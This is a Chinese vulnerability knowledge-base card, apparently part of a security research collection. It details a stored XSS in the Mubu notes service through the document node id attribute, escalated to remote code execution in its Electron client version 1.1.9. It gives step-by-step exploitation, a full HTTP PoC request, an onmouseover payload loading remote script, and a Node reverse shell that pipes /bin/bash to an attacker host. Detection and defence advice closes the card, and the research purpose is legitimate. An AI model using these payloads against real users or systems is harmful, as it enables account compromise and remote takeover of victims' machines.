---
id: web-generic-xss-outline-node-id-attribute-breakout-electron-rce
title: 幕布（Electron 笔记）文档节点 id 属性逃逸存储型 XSS：保存 define JSON 的 nodes[].id 拼入 div id 属性，" onmouseover 注入外链 script，分享/精选浏览与客户端自动同步后触发 Electron RCE
type: scenario
domain: web
path: web/generic/xss
technique: outline-node-id-attribute-breakout-stored-xss-electron-rce
tags:
- web
- xss
- stored-xss
- attribute-injection
- electron
- rce
- nodejs
- notes
- client
cve: []
affected_versions: 1.1.9
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T19:37:29+08:00'
  notes: 已对照原文全文与关键截图逐项核对：/api/document/save 的 define JSON nodes[].id 拼入 div id、双引号闭合注入 script 弹框、事件型 onmouseover 外链 script 载荷、Electron require('child_process').exec('calc.exe') 与 Mac net.Socket 反弹 shell、分享/精选与客户端自动同步触发路径、1.1.9 下搜索框/文件夹名 XSS 仍可用与昵称/文档名已修复的边界，均与原文一致。无 sources/source_url 字段，domain 与 path 首段一致，正文未含赛事名；原文明确以 1.1.9 最新版为受影响版本，保留。
url: /docs/web/generic/xss/web-generic-xss-outline-node-id-attribute-breakout-electron-rce/
draft: false
kb_aliases:
- 幕布 文档节点 id 属性逃逸 XSS
- mubu 存储型 XSS
- nodes id 属性注入
- define nodes id XSS
- 笔记客户端 XSS 转 RCE
- onmouseover onload 隐藏 payload
- 分享文档 精选 存储型 XSS
---

## 一句话结论

幕布文档保存接口 `/api/document/save` 的 `define` JSON 中 `nodes[].id` 被原样拼进渲染页 `<div id="...">`：用 `"` 闭合 id 属性后可直接注入 `<script>alert(1)</script>`（弹框但文档页面会回显错乱 HTML）；改用 `" onmouseover="s=createElement('script');body.appendChild(s);s.src='https://xsspt/xxx'` 后文档外观保持正常，鼠标悬浮即加载外链 JS。把文档分享或投稿到精选诱导登录用户浏览，或等其 Electron 客户端“自动同步”后在客户端查看该文档，即可在同一渲染进程里 `require('child_process')` 执行命令（Windows `calc.exe`、Mac 反弹 shell）。

## 原理

- **数据流**：保存文档请求形如 `docId=hWZRPI0Qsp&name=test3&baseVersion=...&clientId=...&itemCount=1&define={"nodes":[{"id":"2a616a056e9c0202","text":"test31","modified":...,"finish":false,"collapsed":false,"images":[]}]}`。对应编辑页 DOM 中，节点 id 被作为节点 div 的 `id` 属性（DevTools 可见 `div#node-wrapper.node-tree > div#<节点id>`）。
- **属性逃逸**：`nodes[].id` 未做 HTML 属性转义，`"` 即可闭合 `id="..."`。初版 payload `" ><script>alert(1)</script>` 在 `https://mubu.com/edit/<docId>` 成功弹框，但后面错乱的标签代码会被渲染出来，文档不再像正常文档。
- **隐藏 payload**：改为在 id 里注入事件属性 `" onmouseover="s=createElement('script');body.appendChild(s);s.src='https://xsspt/xxx'`，DOM 结构不被破坏，文档显示正常；用户鼠标悬浮该节点时动态 append 外链 `<script>`（浏览器直接内联执行脚本；Web 端受 no-referrer-when-downgrade 限制需用 https JS，客户端不限制）。
- **为什么一个 XSS 就是 RCE**：客户端为 Electron 应用且开启 nodeIntegration，页面脚本直接拥有 Node 能力：`require('child_process').exec('calc.exe')`（Windows 实测弹计算器）；Mac 可用 `require('net')` + `require('child_process').exec('/bin/bash')` 建立 socket 把 shell 管道到攻击者端口（反弹 shell）。
- **跨端传递**：分享链接是公开的（不登录也能看），但只有登录用户、且在客户端里打开才触发 RCE。PC 客户端不能直接查看精选/分享页（默认用 PC 浏览器打开），客户端也未注册自定义 URL Scheme，浏览器到客户端缺桥；作者用客户端的“自动同步”当桥：让已登录受害者把恶意文档保存到自己账号（主动方式先弹登录框诱导登录），客户端同步后在客户端里查看即触发。
- **修复状态边界**：同类的更早发现中，1.1.9 下搜索框反射 XSS、文件夹名存储 XSS 仍可行；昵称存储 XSS、文档名 XSS（脑图查看触发）已修复；标题、头像、图片文件名被过滤，标签无效。本卡只覆盖 1.1.9 仍可用的正文节点 id 注入。

## 触发条件

- 目标为同一笔记服务的文档编辑/查看页与 Electron 桌面客户端（1.1.9）。
- 攻击者能以自己账号调用 `/api/document/save` 保存带恶意 `nodes[].id` 的文档。
- 受害者处于登录状态并浏览分享/精选文档，或把该文档同步到自己的客户端后打开（客户端自动同步/客户端内查看）。
- 事件型 payload 需受害者鼠标悬浮在被注入节点上；`<script>` 初版直接执行但破坏显示。
- 外链 JS 需 https；客户端内可用站外 JS 或直接执行 Node 代码。

## 利用步骤

1. 登录网页端，打开任意文档进入编辑页，F12 查看节点 DOM：发现节点渲染为 `<div id="<节点id>" class="node">`，id 来自服务端保存的节点 JSON。
2. 抓保存请求 `/api/document/save`，确认参数 `define={"nodes":[{"id":"<id>","text":...}]}`。
3. 注入测试：把 `id` 改成 `2a616a056e9c0202" ><script>alert(1)</script>` 提交，重新打开 `/edit/<docId>`，弹出 alert(1)（页面会显示错乱 HTML）。
4. 换成事件型 payload：把 `id` 改成 `2a616a056e9c0202" onmouseover="s=createElement('script');body.appendChild(s);s.src='https://attacker/x.js'`，保存后文档外观正常，悬浮该节点即加载外链 JS。
5. 分发：分享该文档链接或投稿到精选，等其他登录用户查看；主动方式是在页面弹登录框诱导用户登录后把该文档保存到其账号。
6. 客户端落地：受害者账号在客户端处于登录态，客户端自动同步该文档；用户打开文档查看时客户端渲染同一 DOM，触发 XSS。
7. 外链 JS 内执行 Electron/Node 命令：Windows `require('child_process').exec('calc.exe')`；Mac 用 `net.Socket` 连攻击者端口并把 `/bin/bash` 管道过去做反弹 shell。

## PoC

保存请求（把恶意 `id` 放入 `define`）：

```http
POST /api/document/save HTTP/1.1
Host: mubu.com
Content-Type: application/x-www-form-urlencoded

docId=hWZRPI0Qsp&name=test3&baseVersion=1554869688734&clientId=35a16a05743e74015&itemCount=1&define={"nodes":[{"id":"2a616a056e9c0202\" ><script>alert(1)</script>","text":"test31","modified":1554869898538,"finish":false,"collapsed":false,"images":[]}]}
```

保持外观的事件型 payload（id 前缀为原节点 id，后接闭合双引号）：

```text
" onmouseover="s=createElement('script');body.appendChild(s);s.src='https://xsspt/xxx'
```

Electron 客户端 payload：

```javascript
// Windows：弹计算器
require('child_process').exec('calc.exe')

// Mac：反弹 shell
var net = require("net"), sh = require("child_process").exec("/bin/bash");
var client = new net.Socket();
client.connect(2333, "attacker-ip", function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});
```

## 变体与关联

- 关联：[[web-generic-xss-electron-nodeintegration-renderer-rce]]（Electron nodeIntegration XSS→RCE 通用链，本卡只是该链在笔记客户端上经文档节点 id 存储型 XSS 的入口）。
- 关联：[[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]（属性逃逸 + onmouseover 无尖括号事件载荷）。
- 关联：[[web-generic-xss-xmind2020-topic-audio-onerror-electron-rce]]、[[web-generic-xss-goby-xpoweredby-header-xss-import-node-rce]]、[[web-generic-xss-antsword-webshell-response-electron-rce]]（其它 Electron 客户端 XSS→RCE 案例）。
- 同文变体（1.1.9 修复状态不同）：搜索框反射 XSS、文件夹名存储 XSS（点击文件夹触发）仍可用；文档名 XSS（脑图演示触发）与昵称存储 XSS 已修复；标题/头像/图片文件名做过滤，标签无效。
- 变体（payload 形态）：`<script>` 直接执行但破坏文档展示；事件属性版文档外观正常但需悬浮触发；也可换 onload/onerror/onclick 等事件。
- 变体（跨端桥）：无自定义 URL Scheme 时用客户端自动同步把文档带进客户端；若客户端注册了 scheme 可直接拉起打开文档。
- 边界：RCE 依赖 Electron 开启 nodeIntegration；若开启 contextIsolation 或关闭 nodeIntegration，XSS 仅停留在 Web 层。

## 检测与防御

- 服务端：`nodes[].id` 应限制为固定格式（如纯 hex/数字）并做唯一性校验；输出到 HTML 属性前做属性转义（`"` → `&quot;`）。
- 前端：避免字符串拼 HTML，使用 `setAttribute`/`textContent`；加 CSP；对用户/Sync 内容统一消毒。
- Electron：`nodeIntegration: false`、`contextIsolation: true`、`sandbox: true`；不要用带 Node 能力的窗口渲染远程/同步内容；禁用 `require` 暴露。
- 检测：请求体 `define` 的 `id` 字段中出现引号、尖括号、`script`、`on*=` 等；分享/精选文档 HTML 中出现事件属性；客户端渲染可疑外链脚本。
- 应急：下架/清理含恶意节点的文档，重置相关账号会话。
